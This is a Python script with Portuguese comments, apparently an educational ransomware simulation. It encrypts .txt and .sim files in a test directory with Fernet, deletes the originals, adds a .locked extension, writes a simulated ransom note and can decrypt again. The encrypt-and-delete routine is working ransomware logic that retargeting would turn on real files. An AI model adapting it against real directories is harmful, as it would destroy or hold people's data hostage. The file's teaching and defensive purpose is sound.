# -*- coding: utf-8 -*-
#
# ThreatLens: Módulo de Simulação de Ransomware
# Propósito: Demonstrar o processo de criptografia e descriptografia de arquivos
# em um ambiente controlado para fins educacionais e de segurança defensiva.
#
# Requer a biblioteca 'cryptography' (pip install cryptography)
#
import os
from cryptography.fernet import Fernet

# --- Configurações ---
# Arquivo para armazenar a chave de criptografia
KEY_FILE = "encryption.key"
# Arquivo de mensagem de resgate simulada
MESSAGE_FILE = "READ_ME_TO_RECOVER_YOUR_FILES.txt"
# Extensões de arquivo que o script irá "atacar" (simulação)
TARGET_EXTENSIONS = ['.txt', '.sim']
# Diretório de teste (será criado e usado para simulação)
TEST_DIR = "test_files"

def generate_key():
    """Gera uma nova chave Fernet e a salva em um arquivo."""
    key = Fernet.generate_key()
    with open(KEY_FILE, "wb") as key_file:
        key_file.write(key)
    return key

def load_key():
    """Carrega a chave Fernet do arquivo."""
    return open(KEY_FILE, "rb").read()

def encrypt_file(file_path, fernet):
    """Criptografa um arquivo e o renomeia."""
    with open(file_path, "rb") as file:
        file_data = file.read()
    
    encrypted_data = fernet.encrypt(file_data)
    
    # Renomeia o arquivo original para .locked (simulação)
    new_file_path = file_path + ".locked"
    with open(new_file_path, "wb") as file:
        file.write(encrypted_data)
        
    os.remove(file_path)
    print(f"[+] Arquivo criptografado: {file_path} -> {new_file_path}")

def decrypt_file(file_path, fernet):
    """Descriptografa um arquivo .locked e o renomeia de volta."""
    try:
        with open(file_path, "rb") as file:
            encrypted_data = file.read()
        
        decrypted_data = fernet.decrypt(encrypted_data)
        
        # Remove a extensão .locked
        original_file_path = file_path.replace(".locked", "")
        with open(original_file_path, "wb") as file:
            file.write(decrypted_data)
            
        os.remove(file_path)
        print(f"[+] Arquivo descriptografado: {file_path} -> {original_file_path}")
    except Exception as e:
        print(f"[-] Erro ao descriptografar {file_path}: {e}")

def create_test_files():
    """Cria arquivos de teste no diretório TEST_DIR."""
    if not os.path.exists(TEST_DIR):
        os.makedirs(TEST_DIR)
        
    print(f"[*] Criando arquivos de teste em '{TEST_DIR}'...")
    
    files_to_create = [
        ("documento_secreto.txt", "Este é um documento de teste importante."),
        ("dados_simulados.sim", "A B C D E F G H I J K L M N O P Q R S T U V W X Y Z"),
        ("nao_tocado.log", "Este arquivo não deve ser criptografado."),
    ]
    
    for filename, content in files_to_create:
        file_path = os.path.join(TEST_DIR, filename)
        with open(file_path, "w") as f:
            f.write(content)
        print(f"  - Criado: {filename}")

def create_ransom_message():
    """Mensagem de resgate simulada."""
    message = """
    [!!!] SEUS ARQUIVOS FORAM CRIPTOGRAFADOS [!!!]
    
    Seus documentos, fotos e outros arquivos importantes foram criptografados
    usando um algoritmo de criptografia forte.
    
    Para fins de estudo e simulação, a chave de descriptografia foi salva em:
    'encryption.key'
    
    Em um ataque real, você teria que pagar um resgate para obter a chave.
    
    
    Instruções de Descriptografia:
    1. Execute o script com a opção 'decrypt'.
    2. Certifique-se de que o arquivo 'encryption.key' esteja presente.
    
    ------------------------------------------------------------------
    HyLens - Simulação de Ransomware
    ------------------------------------------------------------------
    """
    with open(MESSAGE_FILE, "w") as f:
        f.write(message)
    print(f"[*] Mensagem de resgate simulada criada: {MESSAGE_FILE}")

def scan_and_process(action):
    """Varrer o diretório de teste e executa a ação (encrypt ou decrypt)."""
    if not os.path.exists(TEST_DIR):
        print(f"[-] Diretório de teste '{TEST_DIR}' não encontrado. Crie os arquivos de teste primeiro.")
        return

    if action == "encrypt":
        print("\n[--- INICIANDO CRIPTOGRAFIA SIMULADA ---]")
        key = generate_key()
        fernet = Fernet(key)
        create_ransom_message()
        
        for root, _, files in os.walk(TEST_DIR):
            for file in files:
                file_path = os.path.join(root, file)
                if any(file.endswith(ext) for ext in TARGET_EXTENSIONS):
                    encrypt_file(file_path, fernet)
        print("[--- CRIPTOGRAFIA CONCLUÍDA ---]")
        print(f"[*] Chave de criptografia salva em '{KEY_FILE}'.")
        
    elif action == "decrypt":
        print("\n[--- INICIANDO DESCRIPTOGRAFIA SIMULADA ---]")
        if not os.path.exists(KEY_FILE):
            print(f"[-] Arquivo de chave '{KEY_FILE}' não encontrado. Não é possível descriptografar.")
            return
            
        key = load_key()
        fernet = Fernet(key)
        
        for root, _, files in os.walk(TEST_DIR):
            for file in files:
                file_path = os.path.join(root, file)
                if file.endswith(".locked"):
                    decrypt_file(file_path, fernet)
        
        if os.path.exists(MESSAGE_FILE):
            os.remove(MESSAGE_FILE)
            print(f"[*] Mensagem de resgate removida: {MESSAGE_FILE}")
            
        print("[--- DESCRIPTOGRAFIA CONCLUÍDA ---]")
        
    else:
        print("[-] Ação inválida. Use 'encrypt' ou 'decrypt'.")

if __name__ == "__main__":
    import sys
    
    if len(sys.argv) < 2:
        print("Uso: python3 simulated_ransom.py <ação>")
        print("Ações disponíveis: create_files, encrypt, decrypt")
        sys.exit(1)
        
    action = sys.argv[1]
    
    if action == "create_files":
        create_test_files()
    elif action in ["encrypt", "decrypt"]:
        scan_and_process(action)
    else:
        print("[-] Ação inválida. Use 'create_files', 'encrypt' ou 'decrypt'.")
